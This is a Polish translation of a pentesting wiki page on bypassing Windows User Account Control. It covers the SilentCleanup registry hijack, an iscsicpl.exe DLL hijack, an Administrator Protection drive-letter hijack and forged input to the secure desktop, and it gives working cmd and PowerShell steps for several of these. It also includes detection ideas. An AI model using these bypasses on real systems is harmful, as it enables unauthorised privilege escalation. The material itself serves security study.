### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>Obejście UAC za pomocą zadania `SilentCleanup` (`HKCU\Environment\windir`)

`SilentCleanup` uruchamia `cleanmgr.exe` z najwyższymi uprawnieniami i rozwija zmienną `%windir%` ze środowiska użytkownika. Jeśli kontrolujesz `HKCU\Environment\windir`, możesz przekierować to rozwinięcie do dowolnego polecenia i uzyskać wysoki poziom integralności bez okna dialogowego z monitem o zgodę.<sup>[[8]](#references)</sup> Tę metodę warto nadal testować w nowszych kompilacjach, ponieważ UACME wciąż uwzględnia tę technikę, a najnowsze zgłoszenia wskazują, że w systemie Windows 11 24H2 mogą być potrzebne jedynie niewielkie korekty cudzysłowów.<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

Jeśli w danej kompilacji zadanie ujmuje ścieżkę w cudzysłowy, ponów próbę, dodając cudzysłów na końcu ładunku (na przykład `cmd.exe"`). Po testach zawsze usuń `HKCU\Environment\windir`.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>Więcej metod obejścia UAC

Wiele klasycznych metod obejścia UAC, które wykorzystują przepływy interfejsu użytkownika, obiekty COM lub interakcję z pulpitem, wymaga **pełnej sesji interaktywnej** ofiary; zwykła powłoka `nc.exe` lub usługa działająca w **sesji 0** często nie wystarczą.

Często można to rozwiązać za pomocą sesji **meterpreter** . Przenieś się do **procesu** , którego wartość **Session** wynosi **1**:

![Wskaż ms-settings na niestandardowe rozszerzenie (.thm) i przypisz to rozszerzenie do naszego payloadu — więcej metod obejścia UAC: Możesz to zrobić za pomocą sesji meterpreter. Przenieś się do procesu, którego wartość Session...](<../../images/image (863).png>)

(_explorer.exe_ powinien działać)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>Obejście UAC z użyciem GUI

Jeśli masz dostęp do **GUI, możesz po prostu zaakceptować monit UAC** , gdy się pojawi; w rzeczywistości nie potrzebujesz technicznego obejścia. Dlatego uzyskanie sesji GUI często wystarcza, by ominąć utrudnienia powodowane przez UAC.

Co więcej, jeśli uzyskasz sesję GUI, z której ktoś korzystał (potencjalnie przez RDP), znajdziesz tam **narzędzia działające jako administrator** , z których możesz na przykład **uruchomić** **cmd** bezpośrednio **jako administrator** bez ponownego wyświetlenia monitu UAC, na przykład za pomocą [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). Może to być nieco bardziej **dyskretne**.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>Głośne, siłowe obejście UAC

Jeśli hałas nie stanowi problemu, narzędzie takie jak [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) może wielokrotnie żądać podwyższenia uprawnień, aż użytkownik je zaakceptuje.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>Własna metoda obejścia — podstawowa metodologia obchodzenia UAC

Jeśli przyjrzysz się **UACME** , zauważysz, że **wiele metod obejścia UAC wykorzystuje podmianę biblioteki DLL** (często polegającą na tym, że uruchomiony z podwyższonymi uprawnieniami plik binarny ładuje kontrolowaną przez atakującego bibliotekę DLL z zapisywalnej lokalizacji). [Przeczytaj ten tekst, aby dowiedzieć się, jak znaleźć lukę umożliwiającą podmianę biblioteki DLL](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. Znajdź plik binarny, który **automatycznie uzyskuje podwyższone uprawnienia** (sprawdź, czy po uruchomieniu działa na wysokim poziomie integralności).
2. Za pomocą procmon znajdź zdarzenia „**NAME NOT FOUND**”, które mogą wskazywać na podatność na **podmianę biblioteki DLL**.
3. Prawdopodobnie trzeba będzie **zapisać** bibliotekę DLL w jednej z **chronionych lokalizacji** (takiej jak C:\Windows\System32), do których nie masz uprawnień do zapisu. Możesz to obejść, używając:
   1. **wusa.exe**: Windows 7, 8 i 8.1. Umożliwia wypakowanie zawartości pliku CAB do chronionych lokalizacji (ponieważ to narzędzie działa na wysokim poziomie integralności).
   2. **IFileOperation**: Windows 10.
4. Przygotuj **skrypt** , który skopiuje bibliotekę DLL do chronionej lokalizacji, a następnie uruchomi podatny plik binarny automatycznie uzyskujący podwyższone uprawnienia.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>Inna technika obejścia UAC

Polega na sprawdzeniu, czy **plik binarny automatycznie uzyskujący podwyższone uprawnienia** próbuje **odczytać** z **rejestru** **nazwę/ścieżkę** **pliku binarnego** lub **polecenia** , które ma zostać **wykonane** (jest to szczególnie interesujące, jeśli plik binarny szuka tych informacji w **HKCU**).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>Obejście UAC przez podmianę biblioteki DLL z `SysWOW64\iscsicpl.exe` + użytkownika `PATH`

32-bitowy plik `C:\Windows\SysWOW64\iscsicpl.exe` jest plikiem binarnym **automatycznie uzyskującym podwyższone uprawnienia** , którego można nadużyć do załadowania `iscsiexe.dll` zgodnie z kolejnością wyszukiwania. Jeśli możesz umieścić złośliwy plik `iscsiexe.dll` w folderze **zapisywalnym przez użytkownika** , a następnie zmodyfikować zmienną `PATH` bieżącego użytkownika (na przykład przez `HKCU\Environment\Path`), tak aby system przeszukiwał ten folder, Windows może załadować bibliotekę DLL atakującego do procesu `iscsicpl.exe` działającego z podwyższonymi uprawnieniami **bez wyświetlania monitu UAC**.<sup>[[1]](#references)[[6]](#references)</sup>

Praktyczne uwagi:
- Jest to przydatne, gdy bieżący użytkownik należy do grupy **Administratorzy** , ale z powodu UAC działa z poziomem **średniej integralności** .
- Kopia **SysWOW64** jest właściwa dla tego obejścia. Traktuj kopię **System32** jako osobny plik binarny i niezależnie zweryfikuj jego działanie.
- Mechanizm łączy **automatyczne podwyższanie uprawnień** z **przejęciem kolejności wyszukiwania bibliotek DLL**, dlatego ten sam sposób pracy z ProcMon, który sprawdza się przy innych obejściach UAC, jest przydatny do zweryfikowania braku ładowanej biblioteki DLL.

Minimalny przebieg:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Pomysły na wykrywanie:
- Generuj alerty dotyczące polecenia `reg add` / zapisów w rejestrze do `HKCU\Environment\Path`, po których bezpośrednio następuje uruchomienie `C:\Windows\SysWOW64\iscsicpl.exe`.
- Szukaj pliku `iscsiexe.dll` w lokalizacjach **kontrolowanych przez użytkownika** , takich jak `%TEMP%` lub `%LOCALAPPDATA%\Microsoft\WindowsApps`.
- Koreluj uruchomienia `iscsicpl.exe` z nieoczekiwanymi procesami potomnymi lub ładowaniem bibliotek DLL spoza standardowych katalogów systemu Windows.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>Nowsze badania warte osobnego sprawdzenia

Niektóre łańcuchy ataków opublikowane po 2024 roku nie przypominają już klasycznych przejęć rejestru `HKCU\Software\Classes`. Na przykład zatruwanie pamięci podręcznej kontekstu aktywacji może łączyć **zmianę mapowania dysku** i **przekierowanie DLL** , aby przejść ze średniego do wysokiego poziomu integralności za pośrednictwem zaufanych interfejsów użytkownika / automatycznie podwyższających uprawnienia plików binarnych, takich jak `ctfmon.exe`, a później także celów takich jak `fodhelper.exe`. Zamiast powielać tutaj obszerny kod PoC, sprawdź zwięzłe przykłady ładunków w:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Ochrona administratora (wersja zapoznawcza): przejęcie litery dysku za pośrednictwem mapy urządzeń DOS dla pojedynczej sesji logowania

> [!NOTE]
> Na sierpień 2026 r. Microsoft nadal opisuje Ochronę administratora jako **wersję zapoznawczą Insider**: wdrożenie z października 2025 r. zostało wycofane, a jego realizację zaplanowano na późniejszy termin. Przed testowaniem tych łańcuchów upewnij się, że **Tryb zatwierdzania przez administratora z ochroną administratora** jest rzeczywiście włączony, a urządzenie zostało uruchomione ponownie; sam standardowy ciąg wersji 25H2 nie dowodzi, że ta funkcja jest aktywna.<sup>[[10]](#references)</sup>

Pełny opis powierzchni ataku `RAiLaunchAdminProcess` / UIAccess w kompilacjach zapoznawczych systemu Windows 11 25H2 znajdziesz na dedykowanej stronie:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

Funkcja „Ochrona administratora” w Windows 11 25H2 używa tokenów administratora ukrytego z mapami `\Sessions\0\DosDevices/<LUID>` przypisanymi do sesji. Katalog jest tworzony leniwie przez `SeGetTokenDeviceMap` podczas pierwszego rozwiązywania ścieżki `\??`. Jeśli atakujący podszywa się pod token administratora ukrytego wyłącznie na poziomie **SecurityIdentification**, katalog zostaje utworzony z atakującym jako **właścicielem** (dziedziczy uprawnienie `CREATOR OWNER`), co umożliwia tworzenie dowiązań liter dysków mających pierwszeństwo przed `\GLOBAL??`.<sup>[[7]](#references)</sup>

**Kroki:**

1. Z sesji o niskich uprawnieniach wywołaj `RAiProcessRunOnce`, aby uruchomić niewymagający potwierdzenia proces `runonce.exe` administratora ukrytego.
2. Powiel jego token podstawowy jako token **identyfikacyjny** i podszyj się pod niego podczas otwierania `\??`, aby wymusić utworzenie `\Sessions\0\DosDevices/<LUID>` z atakującym jako właścicielem.
3. Utwórz tam dowiązanie symboliczne `C:` wskazujące na pamięć masową kontrolowaną przez atakującego; późniejsze operacje na systemie plików w tej sesji będą rozwiązywać ścieżkę `C:` do ścieżki atakującego, umożliwiając przejęcie biblioteki DLL lub pliku bez wyświetlania monitu.

**PoC w PowerShellu (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

Na hostach w wersji zapoznawczej funkcja Ochrona administratora rejestruje zatwierdzenia i niepowodzenia jako zdarzenia ETW **15031** i **15032** u dostawcy `Microsoft-Windows-LUA`. Zdarzenia zawierają identyfikator SID żądającego, ścieżkę aplikacji, wynik, zarządzane konto administratora i metodę uwierzytelniania, więc powtarzane próby wykorzystania luk lub nieudane sterowanie interfejsem nie pozostają niewidoczne dla telemetrii.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>Przekazywanie danych wejściowych pulpitu zabezpieczonego przez współdzielony obszar pamięci z prawem zapisu

Pomocnik pulpitu zabezpieczonego może podważyć monit UAC, jeśli użytkownik o średnim poziomie integralności może zapisywać dane w jego wejściowym mechanizmie IPC. W opisanej architekturze Steam metoda `IClientSecureDesktop::BStartStreaming` uruchamia `secure_desktop_capture.exe` jako SYSTEM na `winsta0\winlogon`. Udostępnia `Global\SecureDesktopInput_mem-IPCWrapper` z dostępem użytkownika `GENERIC_ALL`; pomocnik odczytuje wpisy z bufora pierścieniowego i wywołuje `SendInput` na pulpicie zabezpieczonym. To coś innego niż UIAccess lub zmiana `PromptOnSecureDesktop`: dane wejściowe przekazuje proces, który już działa na tym pulpicie. Zobacz [inicjalizację IPC usługi](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc), aby dowiedzieć się, jak klient dociera do tego modułu obsługi. <sup>[[15]](#references)[[16]](#references)</sup>

Bufor pierścieniowy ma 128 slotów po 173 bajty. Liczniki zapisu i odczytu znajdują się pod adresami `0x414` i `0x418`, a slot `N` pod adresem `0x41c + 173*N`. Ustaw pierwszy bajt slotu na `0`, aby oznaczyć tekst jawny, skopiuj bezpośrednio za nim 40-bajtową strukturę Windows `INPUT`, a następnie zwiększ licznik zapisu. W przypadku administratora o średnim poziomie integralności, któremu wyświetla się monit zgody, naciśnięcie i zwolnienie klawisza `Y` może aktywować przycisk potwierdzający UAC po uruchomieniu pliku wykonywalnego żądającego podwyższenia uprawnień; nie może jednak odpowiedzieć na monit o poświadczenia standardowego użytkownika. **Bramka zgody nadal ma znaczenie**: pomocnik przekazuje dane wejściowe dopiero po zatwierdzeniu przez użytkownika monitu `InputEnabled` na bieżący, 90-dniowy okres autoryzacji. Samo mapowanie z prawem odczytu i zapisu nie dowodzi, że dane wejściowe docierają do monitu; porównaj licznik odczytu przed kontrolowanym testem i po nim. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Microsoft Docs – Jak działa Kontrola konta użytkownika](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – zbiór technik omijania UAC](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – skaner zgodności i program uruchamiający do omijania UAC](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – KONNI wykorzystuje sztuczną inteligencję do generowania backdoorów PowerShell](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – Operacja TrueChaos: wykorzystanie luki 0-day przeciwko celom rządowym w Azji Południowo-Wschodniej](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – omijanie ochrony administratora w systemie Windows](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – omijanie UAC za pomocą zadania SilentCleanup](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – obejścia UnifiedConsent, TabTip i Narratora przy ustawieniu „Zawsze powiadamiaj”](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – Ochrona administratora](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – Wywoływanie lokalnych serwerów RPC systemu Windows z .NET](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte ulepsza CoolClient za pomocą podpisanego rootkita jądra systemu Windows](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: w pełni niewykrywalny trojan dla systemu Windows, stworzony do szpiegowania, kradzieży i zastraszania](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – Otwieranie zaworu](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – Przykłady PoC do otwierania zaworu](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [Oryginalny PoC obejścia UAC w QuickAssist](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Zasady BrowserExecutableFolder w Microsoft Edge WebView2](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – obejście ochrony administratora przez nadużycie dostępu do interfejsu użytkownika](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
